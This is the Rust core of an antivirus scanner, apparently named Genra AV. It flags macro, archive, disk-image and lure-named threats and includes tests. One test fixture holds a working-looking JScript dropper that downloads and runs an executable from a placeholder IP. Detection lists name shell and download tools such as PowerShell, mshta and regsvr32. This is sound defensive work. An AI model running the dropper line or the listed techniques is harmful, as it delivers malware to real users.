//! Genra AV core: reads a file, extracts what rules match on, and returns a verdict.
//! It never runs the file's code, never writes to it, and never sends it anywhere.

pub mod clean;
pub mod extract;
pub mod facts;
#[cfg(test)]
mod fuzz_seeds;
pub mod heur;
pub mod iso;
pub mod ovba;
pub mod paths;
pub mod pdf;
pub mod pe;
pub mod programs;
pub mod quarantine;
pub mod rar;
pub mod reputation;
pub mod rtf;
pub mod rules;
pub mod scanner;
pub mod targets;
pub mod yara;

use extract::{Kind, VbaModule};
use rules::{Pack, Severity};
use serde::Serialize;
use sha2::{Digest, Sha256};

#[derive(Debug, Serialize)]
pub struct Finding {
    pub rule: String,
    pub family: String,
    pub severity: Severity,
    pub message_vi: String,
    /// English, when the rule carries it (`None`: show `message_vi`).
    pub message_en: Option<String>,
    /// Whether this finding on its own may move the file into quarantine. False for a match on
    /// a public hash feed that is not marked `trusted` (anyone can upload a clean file there).
    pub auto_quarantine: bool,
}

#[derive(Debug, Serialize)]
pub struct Report {
    pub sha256: String,
    pub kind: Kind,
    pub vba_modules: Vec<VbaModule>,
    pub findings: Vec<Finding>,
    /// Highest severity found; `None` means nothing to report.
    pub verdict: Option<Severity>,
    /// The file's hash is on the pack's allow list, so rule matches were dropped.
    pub allowed: bool,
}

impl Report {
    /// True when a rule, a built-in heuristic or a trusted hash list says malware. A hit on an
    /// untrusted hash feed alone never quarantines.
    pub fn should_quarantine(&self) -> bool {
        self.findings.iter().any(|f| f.severity == Severity::Malware && f.auto_quarantine)
    }
}

/// Macro entry points that run without the user asking (Office runs them on open/close).
const AUTO_EXEC: &[&str] = &[
    "auto_open", "auto_close", "autoopen", "autoclose", "autoexec", "workbook_open",
    "workbook_beforeclose", "document_open", "document_close", "presentation_open",
];
/// Calls that reach outside the document: other programs, the network, other files.
const REACHES_OUT: &[&str] = &[
    "shell", "createobject", "urldownloadtofile", "powershell", "wscript", "mshta", "regsvr32",
    "savecopyas", "startuppath", "xlstart", "onsheetactivate", "vbproject", "codemodule", "kill ",
];

/// Version of the built-in checks. Part of the scan cache's fingerprint: raising it makes every
/// cached "clean" verdict be checked again with the new checks.
pub const ENGINE: u32 = 6;

/// Most entries looked at inside one plain zip, and how deep archives inside archives are opened.
const ZIP_ENTRIES: usize = 2_000;
const ZIP_DEPTH: usize = 2;
/// Extensions that run code: an encrypted zip holding one cannot be checked and is a common trick.
const PROGRAM_EXT: &[&str] = &["exe", "scr", "com", "pif", "cpl", "dll", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "bat", "cmd", "lnk", "msi", "jar", "iso", "img"];

/// [`scan_with`] plus the checks that need the file's name: disguised names, scripts and shortcuts
/// by type, and what is inside a plain zip (each entry scanned the same way, a few levels deep).
pub fn scan_named(name: &str, bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>) -> Report {
    // One YARA time budget for the file and every archive entry inside it.
    yara::with_budget(|| extract::with_shared_budget(|| scan_named_at(name, bytes, pack, reputation, 0)))
}

fn scan_named_at(name: &str, bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>, depth: usize) -> Report {
    let mut report = scan_with(bytes, pack, reputation);
    if report.allowed {
        return report;
    }
    let mut extra = heur::name_findings(name);
    extra.extend(heur::script_findings(name, bytes));
    let shapes = heur::script_shape_findings(name, bytes);
    // One script, one verdict: a shape finding only adds when the older check said nothing.
    if !extra.iter().any(|f| f.family == "script") {
        extra.extend(shapes);
    } else {
        extra.extend(shapes.into_iter().filter(|f| f.rule == "builtin.script_memory_load" || f.rule == "builtin.script_defender_exclusion"));
    }
    extra.extend(heur::url_findings(name, bytes));
    extra.extend(heur::lnk_findings(bytes));
    if rtf::is_rtf(bytes) {
        extra.extend(rtf::findings(bytes));
    }
    if report.kind == extract::Kind::Ole {
        extra.extend(rtf::ole_findings(bytes));
    }
    extra.extend(pdf::findings(bytes));
    extra.extend(programs::findings(name, bytes));
    if report.kind == extract::Kind::Zip {
        if extract::is_office_package(bytes) {
            extra.extend(office_object_findings(bytes));
        } else {
            extra.extend(zip_findings(bytes, pack, reputation, depth));
        }
    } else if rar::is_rar(bytes) {
        extra.extend(rar_findings(bytes, pack, reputation, depth));
    } else if iso::is_iso(bytes) {
        extra.extend(iso_findings(bytes, pack, reputation, depth));
    }
    report.findings.extend(extra);
    report.verdict = report.findings.iter().map(|f| f.severity).max();
    report
}

/// One file inside an archive or disk image, with its bytes when they can be read.
struct Inner<'a> {
    name: String,
    encrypted: bool,
    hidden: bool,
    data: Option<std::borrow::Cow<'a, [u8]>>,
}

/// Program and script extensions a lure dresses up: the double-click runs them.
const RUNS_ON_CLICK: &[&str] = &["exe", "scr", "com", "pif", "cpl", "js", "jse", "vbs", "vbe", "wsf", "hta", "bat", "cmd", "ps1", "msi", "jar"];
/// Scripts and shortcuts: a disk image that holds only one of these exists to run it.
const SCRIPT_OR_SHORTCUT: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "hta", "bat", "cmd", "ps1", "lnk", "scr", "pif", "com"];
/// The same for an archive whose entry cannot be read. Batch and PowerShell files are left out:
/// colleagues do send each other one of those in an archive.
const LONE_IN_ARCHIVE: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "hta", "lnk", "scr", "pif", "com"];
/// Words of the paperwork mail lures pretend to be (English and Vietnamese, with and without marks).
/// Not here: words that real programs carry (scan, document, transfer, bank).
const LURE_WORDS: &[&str] = &[
    "invoice", "purchase order", "payment", "remittance", "quotation", "rfq", "shipping", "shipment", "dhl",
    "fedex", "waybill", "awb", "statement", "contract", "receipt", "hoa don", "hoadon", "hóa đơn", "hoá đơn",
    "bao gia", "baogia", "báo giá", "hop dong", "hopdong", "hợp đồng", "thanh toan", "thanhtoan", "thanh toán",
    "chuyen khoan", "chuyển khoản", "don hang", "đơn hàng", "giao hang", "giao hàng", "cong van", "công văn",
    "thong bao", "thông báo", "quyet dinh", "quyết định",
];
/// Words of a program that really is one: invoicing and shipping software names itself after its job.
const SOFTWARE_WORDS: &[&str] = &["setup", "install", "installer", "update", "portable", "x64", "x86", "win32", "win64", "driver", "viewer", "manager", "client", "plugin", "tool"];

fn ext_of(name: &str) -> String {
    name.rsplit_once('.').map(|(_, x)| x.trim().to_ascii_lowercase()).unwrap_or_default()
}

/// A program named like paperwork: "Hoa don thang 11.exe", "DHL_AWB_7731.scr". Not "HoaDon-Setup.exe".
fn lure_program(name: &str) -> bool {
    let base = name.rsplit(['/', '\\']).next().unwrap_or(name).to_lowercase();
    let ext = ext_of(&base);
    let stem = base.rsplit_once('.').map_or(base.as_str(), |(s, _)| s);
    let split: String = stem.chars().map(|c| if c.is_alphanumeric() { c } else { ' ' }).collect();
    let words: Vec<&str> = split.split_whitespace().collect();
    let text = format!(" {} ", words.join(" "));
    RUNS_ON_CLICK.contains(&ext.as_str())
        && !words.iter().any(|w| SOFTWARE_WORDS.contains(w) || w.ends_with("setup"))
        && LURE_WORDS.iter().any(|w| text.contains(&format!(" {w} ")))
}

fn archive_finding(rule: String, vi: String, en: String) -> Finding {
    Finding { rule, family: "archive".into(), severity: Severity::Suspicious, message_vi: vi, message_en: Some(en), auto_quarantine: false }
}

/// Scans each entry of a plain zip, a RAR archive or a disk image and reports what it finds as
/// `<rule>@<label>` with the entry's name. Entries whose bytes cannot be read (compressed RAR,
/// encrypted) are judged by name. Readers cap entries and bytes, so a crafted archive costs a
/// bounded amount of work.
fn archive_findings(label: &str, entries: Vec<Inner<'_>>, pack: Option<&Pack>, reputation: Option<&reputation::Reputation>, depth: usize) -> Vec<Finding> {
    let mut out = Vec::new();
    let files = entries.len();
    let shortcut = entries.iter().any(|e| !e.hidden && ["lnk", "url"].contains(&ext_of(&e.name).as_str()));
    for e in &entries {
        // Past the budget nothing more can be unpacked, and "cannot be read" would be said of
        // documents that are fine.
        if extract::shared_left() == 0 {
            break;
        }
        let ext = ext_of(&e.name);
        if e.encrypted {
            if PROGRAM_EXT.contains(&ext.as_str()) {
                out.push(archive_finding(
                    format!("builtin.{label}_locked_program"),
                    format!("Tệp nén có mật khẩu chứa chương trình ({}): cách hay dùng để mã độc lọt qua kiểm tra.", e.name),
                    format!("A password-protected archive holds a program ({}): a common way to slip malware past checks.", e.name),
                ));
            }
            continue;
        }
        // What the entry's own bytes show, when they can be read.
        let mut found = Vec::new();
        if let Some(data) = &e.data {
            // An archive inside this one is opened only while the next level is within the limit.
            let k = extract::kind(data);
            let nested = k == extract::Kind::Zip || rar::is_rar(data) || iso::is_iso(data);
            if !(depth + 1 >= ZIP_DEPTH && nested) {
                let inner = scan_named_at(&e.name, data, pack, reputation, depth + 1);
                for f in inner.findings.into_iter().filter(|f| f.severity >= Severity::Suspicious) {
                    found.push(Finding {
                        rule: if f.rule.contains('@') { f.rule } else { format!("{}@{label}", f.rule) },
                        family: f.family,
                        severity: f.severity,
                        message_vi: format!("Trong tệp nén có {}: {}", e.name, f.message_vi),
                        message_en: f.message_en.map(|m| format!("Inside the archive, {}: {m}", e.name)),
                        auto_quarantine: f.auto_quarantine,
                    });
                }
            }
        } else {
            for f in heur::name_findings(&e.name) {
                found.push(Finding { rule: format!("{}@{label}", f.rule), ..f });
            }
        }
        // Then what its name and place say, only when the bytes said nothing: one entry, one finding.
        if found.is_empty() {
            if label == "iso" && e.hidden && shortcut && (PROGRAM_EXT.contains(&ext.as_str()) || ext == "dll") {
                found.push(archive_finding(
                    "builtin.image_hidden_program@iso".into(),
                    format!("Ảnh đĩa có lối tắt và một chương trình bị ẩn ({}): lối tắt sẽ chạy chương trình ẩn.", e.name),
                    format!("The disk image has a shortcut next to a hidden program ({}): the shortcut runs the hidden program.", e.name),
                ));
            } else if lure_program(&e.name) {
                found.push(archive_finding(
                    format!("builtin.archive_lure_program@{label}"),
                    format!("Trong tệp nén là một chương trình đặt tên như giấy tờ ({}): mở nó là chạy chương trình, không phải xem tài liệu.", e.name),
                    format!("The archive holds a program named like paperwork ({}): opening it runs a program, it shows no document.", e.name),
                ));
            } else if files == 1 && ((label == "iso" && SCRIPT_OR_SHORTCUT.contains(&ext.as_str())) || (e.data.is_none() && LONE_IN_ARCHIVE.contains(&ext.as_str()))) {
                found.push(archive_finding(
                    format!("builtin.archive_lone_script@{label}"),
                    format!("Tệp nén chỉ chứa một script hoặc lối tắt ({}): chỉ để bấm vào là chạy.", e.name),
                    format!("The archive holds nothing but a script or shortcut ({}): it exists to be run.", e.name),
                ));
            }
        }
        out.extend(found);
    }
    out
}

/// The entries of a plain zip (not an Office file), read with the Office reader's checks and budget.
fn zip_findings(bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>, depth: usize) -> Vec<Finding> {
    let Ok(entries) = extract::zip_entries(bytes, ZIP_ENTRIES) else { return Vec::new() };
    let inner = entries.into_iter().map(|e| Inner { name: e.name, encrypted: e.encrypted, hidden: false, data: e.data.map(std::borrow::Cow::Owned) }).collect();
    archive_findings("zip", inner, pack, reputation, depth)
}

/// Most bytes of one entry read from a disk image or a stored RAR entry (the quick scan's file cap).
const INNER_CAP: usize = scanner::MAX_FILE as usize;

fn rar_findings(bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>, depth: usize) -> Vec<Finding> {
    let l = rar::list(bytes);
    let mut out = Vec::new();
    if l.headers_encrypted {
        // Offices lock archives this way on purpose: said, not held against the file.
        out.push(Finding { severity: Severity::Info, ..archive_finding(
            "builtin.rar_hidden_names".into(),
            "Tệp RAR khoá cả tên tệp bên trong bằng mật khẩu: không ai kiểm tra được nó chứa gì.".into(),
            "The RAR archive hides even its file names behind a password: nothing inside can be checked.".into(),
        ) });
    }
    let inner = l
        .entries
        .into_iter()
        .filter(|e| !e.dir)
        .map(|e| Inner {
            data: e.stored.filter(|&(_, n)| n <= INNER_CAP).map(|(at, n)| std::borrow::Cow::Borrowed(&bytes[at..at + n])),
            name: e.name,
            encrypted: e.encrypted,
            hidden: false,
        })
        .collect();
    out.extend(archive_findings("rar", inner, pack, reputation, depth));
    out
}

fn iso_findings(bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>, depth: usize) -> Vec<Finding> {
    // Files of an honest image do not overlap, so together they are no larger than it. A crafted
    // one lists the same bytes thousands of times: past the image's own size, names only.
    let mut left = bytes.len();
    let mut inner = Vec::new();
    for e in iso::list(bytes) {
        let data = (e.size <= INNER_CAP && e.size <= left).then(|| {
            left -= e.size;
            std::borrow::Cow::Borrowed(&bytes[e.offset..e.offset + e.size])
        });
        inner.push(Inner { data, name: e.path, encrypted: false, hidden: e.hidden });
    }
    archive_findings("iso", inner, pack, reputation, depth)
}

/// Parts of an Office Open XML file that run code without macros: an RTF chunk (`altChunk`, Word
/// renders it as if it were the document) and embedded OLE objects, checked for the Equation
/// Editor and OLE2Link like an RTF's objects.
fn office_object_findings(bytes: &[u8]) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    extract::office_objects(bytes, |data| {
        let found = if rtf::is_rtf(data) { rtf::findings(data) } else { rtf::ole_findings(data) };
        for f in found {
            if !out.iter().any(|o| o.rule == f.rule) {
                out.push(f);
            }
        }
    });
    out
}

pub fn scan(bytes: &[u8], pack: Option<&Pack>) -> Report {
    scan_with(bytes, pack, None)
}

/// Like [`scan`], and also looks the file's hash up in the pack's hash lists.
pub fn scan_with(bytes: &[u8], pack: Option<&Pack>, reputation: Option<&reputation::Reputation>) -> Report {
    let sha256 = hex::encode(Sha256::digest(bytes));
    let kind = extract::kind(bytes);
    let facts = extract::facts(bytes);
    let mut findings = Vec::new();

    if let Some(pack) = pack {
        for rule in pack.rules.iter().filter(|r| !pack.disabled.contains(&r.id)) {
            if matches(rule, &sha256, &facts.vba) {
                findings.push(Finding {
                    rule: rule.id.clone(),
                    family: rule.family.clone(),
                    severity: rule.severity,
                    message_vi: rule.message_vi.clone(),
                    message_en: rule.message_en.clone(),
                    auto_quarantine: true,
                });
            }
        }
    }
    if let Some(hit) = reputation.and_then(|r| r.lookup(&sha256)) {
        findings.push(Finding {
            rule: format!("hash.{}", hit.file.trim_end_matches(".bin")),
            family: hit.family.clone(),
            severity: hit.severity,
            message_vi: format!("Tệp này khớp với mã độc đã biết ({}).", hit.source),
            message_en: Some(format!("This file matches known malware ({}).", hit.source)),
            auto_quarantine: hit.trusted,
        });
    }
    findings.extend(builtin(&facts));
    if let Some(y) = reputation.and_then(|r| r.yara()) {
        let off = |id: &str| pack.is_some_and(|p| p.disabled.iter().any(|d| d == id));
        findings.extend(y.findings(bytes).into_iter().filter(|f| !off(&f.rule)));
    }

    let allowed = pack.is_some_and(|p| p.allow_sha256.iter().any(|h| h.eq_ignore_ascii_case(&sha256)));
    if allowed {
        findings.clear();
    }
    let verdict = findings.iter().map(|f| f.severity).max();
    Report { sha256, kind, vba_modules: facts.vba, findings, verdict, allowed }
}

fn matches(rule: &rules::Rule, sha256: &str, vba: &[VbaModule]) -> bool {
    let w = &rule.when;
    let any_set = !w.sha256_any.is_empty()
        || !w.vba_module_name_any.is_empty()
        || !w.vba_source_all.is_empty()
        || !w.vba_source_any.is_empty();
    if !any_set {
        return false;
    }
    if !w.sha256_any.is_empty() && !w.sha256_any.iter().any(|h| h.eq_ignore_ascii_case(sha256)) {
        return false;
    }
    if !w.vba_module_name_any.is_empty()
        && !vba.iter().any(|m| w.vba_module_name_any.iter().any(|n| n.eq_ignore_ascii_case(&m.name)))
    {
        return false;
    }
    let lowered: Vec<String> = vba.iter().map(|m| m.source.to_ascii_lowercase()).collect();
    if !w.vba_source_all.is_empty()
        && !lowered.iter().any(|src| w.vba_source_all.iter().all(|s| src.contains(&s.to_ascii_lowercase())))
    {
        return false;
    }
    if !w.vba_source_any.is_empty()
        && !lowered.iter().any(|src| w.vba_source_any.iter().any(|s| src.contains(&s.to_ascii_lowercase())))
    {
        return false;
    }
    true
}

/// Heuristics that work with no pack at all, so a fresh install is never blind to macros.
fn builtin(facts: &extract::Facts) -> Vec<Finding> {
    let mut out = Vec::new();
    if facts.vba_unreadable {
        out.push(Finding {
            rule: "builtin.vba_unreadable".into(),
            family: "macro".into(),
            severity: Severity::Suspicious,
            message_vi: "Tệp có macro nhưng không đọc được mã: không nên mở bằng Excel/Word.".into(),
            message_en: Some("The file has macros whose code cannot be read: do not open it in Excel or Word.".into()),
            auto_quarantine: true,
        });
    }
    // An Auto_Open name alone runs nothing: report XLM only when there is a macro sheet, or the
    // name sits beside VBA it would start.
    let sheets = facts.xlm.iter().any(|x| x.starts_with("Excel 4.0 macro sheet"));
    if sheets || (!facts.xlm.is_empty() && !facts.vba.is_empty()) {
        let runs = facts.xlm.iter().any(|x| x.contains("runs a macro"));
        out.push(Finding {
            rule: if runs { "builtin.xlm_autorun" } else { "builtin.xlm_macro" }.into(),
            family: "macro".into(),
            severity: Severity::Suspicious,
            message_vi: if runs {
                "Tệp có macro Excel 4.0 tự chạy khi mở: kiểu macro cũ mà phần mềm độc hại hay dùng để né quét."
            } else {
                "Tệp có trang macro Excel 4.0: kiểu macro cũ mà phần mềm độc hại hay dùng để né quét."
            }
            .into(),
            message_en: Some(
                if runs {
                    "The file has Excel 4.0 macros that run when it opens: an old macro type malware uses to avoid scanners."
                } else {
                    "The file has an Excel 4.0 macro sheet: an old macro type malware uses to avoid scanners."
                }
                .into(),
            ),
            auto_quarantine: true,
        });
    }
    if facts.workbook_encrypted {
        out.push(Finding {
            rule: "builtin.workbook_encrypted".into(),
            family: "macro".into(),
            severity: Severity::Info,
            message_vi: "Tệp Excel có mật khẩu nên Genra không kiểm được macro Excel 4.0 bên trong.".into(),
            message_en: Some("The Excel file is password-protected, so Genra cannot check it for Excel 4.0 macros.".into()),
            auto_quarantine: false,
        });
    }
    if !facts.remote_templates.is_empty() {
        out.push(Finding {
            rule: "builtin.remote_template".into(),
            family: "remote_template".into(),
            severity: Severity::Suspicious,
            message_vi: "Tệp tự tải nội dung từ ngoài máy khi mở: cách hay dùng để kéo mã độc về.".into(),
            message_en: Some("The file loads content from outside the computer when it opens: a common way to pull in malware.".into()),
            auto_quarantine: true,
        });
    }
    if facts.vba.is_empty() {
        return out;
    }
    let all: String = facts.vba.iter().map(|m| m.source.to_ascii_lowercase()).collect::<Vec<_>>().join("\n");
    let auto = AUTO_EXEC.iter().any(|k| all.contains(k));
    let reach = REACHES_OUT.iter().any(|k| all.contains(k));
    let (rule, severity, msg, msg_en) = match (auto, reach) {
        (true, true) => (
            "builtin.macro_autoexec_reaches_out",
            Severity::Suspicious,
            "Macro tự chạy khi mở tệp và can thiệp ra ngoài tệp (chép tệp, chạy chương trình…).",
            "A macro runs when the file opens and reaches outside the file (copies files, runs programs…).",
        ),
        _ => ("builtin.macro_present", Severity::Info, "Tệp có macro VBA.", "The file has VBA macros."),
    };
    out.push(Finding {
        rule: rule.into(),
        family: "macro".into(),
        severity,
        message_vi: msg.into(),
        message_en: Some(msg_en.into()),
        auto_quarantine: true,
    });
    out
}

#[cfg(test)]
mod archive_tests {
    use super::*;
    use crate::extract::tests::{vba_project_bin, zip_of};

    fn rules(r: &Report) -> Vec<String> {
        r.findings.iter().filter(|f| f.severity >= Severity::Suspicious).map(|f| f.rule.clone()).collect()
    }

    const DROPPER: &[u8] = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");WScript.CreateObject("WScript.Shell").Run("a.exe");"#;

    #[test]
    fn rar_entries_are_judged_by_name_when_compressed_and_scanned_when_stored() {
        // Stored entries are read and scanned like a zip's.
        let r = rar::tests::rar5(&[("hoa-don.js", DROPPER, false), ("note.txt", b"hi", false)]);
        assert_eq!(rules(&scan_named("hoa-don.rar", &r, None, None)), ["builtin.script_download_run@rar"]);
        // A program named like paperwork, and a locked one.
        let r = rar::tests::rar4(&[("DHL_AWB_7731 shipping document.exe", b"MZ", false), ("x.txt", b"a", false)]);
        assert_eq!(rules(&scan_named("dhl.rar", &r, None, None)), ["builtin.archive_lure_program@rar"]);
        let r = rar::tests::rar5(&[("Bao gia thang 12.exe", b"MZ", true)]);
        assert_eq!(rules(&scan_named("bao-gia.rar", &r, None, None)), ["builtin.rar_locked_program"]);
        // Software with an ordinary name stays clean.
        for ok in ["UniKeyNT.exe", "HoaDon-Setup.exe", "Hoa don dien tu 2.1 setup.exe", "Epson Scan 2.exe", "FileTransfer.exe", "Document Scanner.exe", "Statement Viewer.exe"] {
            let r = rar::tests::rar5(&[(ok, b"MZ", false), ("readme.txt", b"a", false)]);
            assert!(rules(&scan_named("phan-mem.rar", &r, None, None)).is_empty(), "{ok}");
        }
        // One batch file a colleague sent, and an archive locked names and all.
        let r = rar::tests::rar5(&[("sao-luu.bat", b"xcopy a b", false)]);
        assert!(rules(&scan_named("sao-luu.rar", &r, None, None)).is_empty());
        let mut locked = rar::tests::rar5(&[]);
        locked.truncate(8);
        locked.extend_from_slice(&[0, 0, 0, 0, 2, 4, 0]);
        let r = scan_named("luong.rar", &locked, None, None);
        assert_eq!((r.findings[0].rule.as_str(), r.verdict), ("builtin.rar_hidden_names", Some(Severity::Info)));
    }

    #[test]
    fn disk_images_shortcut_with_hidden_program_and_lone_scripts() {
        let lnk = crate::heur::tests::lnk(0x08, "..\\..\\Windows\\System32\\rundll32.exe", "");
        let img = iso::tests::image(&[("INVOICE.LNK", &lnk, false), ("UPDATE.DLL", b"MZ", true)], &[]);
        assert_eq!(rules(&scan_named("invoice.iso", &img, None, None)), ["builtin.image_hidden_program@iso"]);
        let img = iso::tests::image(&[("RUN.VBS", b"x", false)], &[]);
        // The image also has an empty DOCS folder; folders do not count as files.
        assert_eq!(rules(&scan_named("run.img", &img, None, None)), ["builtin.archive_lone_script@iso"]);
        let img = iso::tests::image(&[("SETUP.EXE", b"MZ", false), ("AUTORUN.INF", b"x", false)], &[("MANUAL.PDF", b"%PDF")]);
        assert!(rules(&scan_named("driver.iso", &img, None, None)).is_empty());
    }

    #[test]
    fn scripts_and_disguises_inside_a_zip_are_reported_with_the_entry() {
        let z = zip_of(&[("hoa-don/Hoa don thang 11.js", DROPPER), ("doc.txt", b"hello")]);
        let r = scan_named("hoa-don.zip", &z, None, None);
        assert_eq!(rules(&r), ["builtin.script_download_run@zip"]);
        assert!(r.findings[0].message_vi.contains("Hoa don thang 11.js"));
        let z = zip_of(&[("Bao cao.pdf.exe", b"MZ")]);
        assert_eq!(rules(&scan_named("bao-cao.zip", &z, None, None)), ["builtin.name_double_extension@zip"]);
    }

    #[test]
    fn archives_inside_archives_stop_at_the_depth_limit() {
        let inner = zip_of(&[("a.js", DROPPER)]);
        let mid = zip_of(&[("inner.zip", &inner)]);
        let outer = zip_of(&[("mid.zip", &mid)]);
        assert_eq!(rules(&scan_named("o.zip", &mid, None, None)), ["builtin.script_download_run@zip"], "two levels are opened");
        assert!(rules(&scan_named("o.zip", &outer, None, None)).is_empty(), "the third level is not");
    }

    #[test]
    fn a_password_protected_zip_holding_a_program_is_suspicious() {
        // A zip whose entry has the "encrypted" flag set in both headers, as a password zip has.
        let mut z = zip_of(&[("setup.exe", b"MZ....")]);
        for sig in [&b"PK\x03\x04"[..], &b"PK\x01\x02"[..]] {
            let at = memchr::memmem::find(&z, sig).unwrap() + if sig[2] == 3 { 6 } else { 8 };
            z[at] |= 1;
        }
        assert_eq!(rules(&scan_named("tai-lieu.zip", &z, None, None)), ["builtin.zip_locked_program"]);
    }

    #[test]
    fn office_files_are_not_opened_as_archives_and_clean_zips_stay_clean() {
        let docm = zip_of(&[("[Content_Types].xml", b"<Types/>"), ("word/vbaProject.bin", &vba_project_bin())]);
        let r = scan_named("bao-cao.docm", &docm, None, None);
        assert!(!rules(&r).iter().any(|x| x.ends_with("@zip")), "{:?}", rules(&r));
        let z = zip_of(&[("Bao cao.docx", b"PK not really"), ("anh.jpg", b"\xff\xd8"), ("setup.exe", b"MZ")]);
        assert!(rules(&scan_named("tai-lieu.zip", &z, None, None)).is_empty());
    }
}
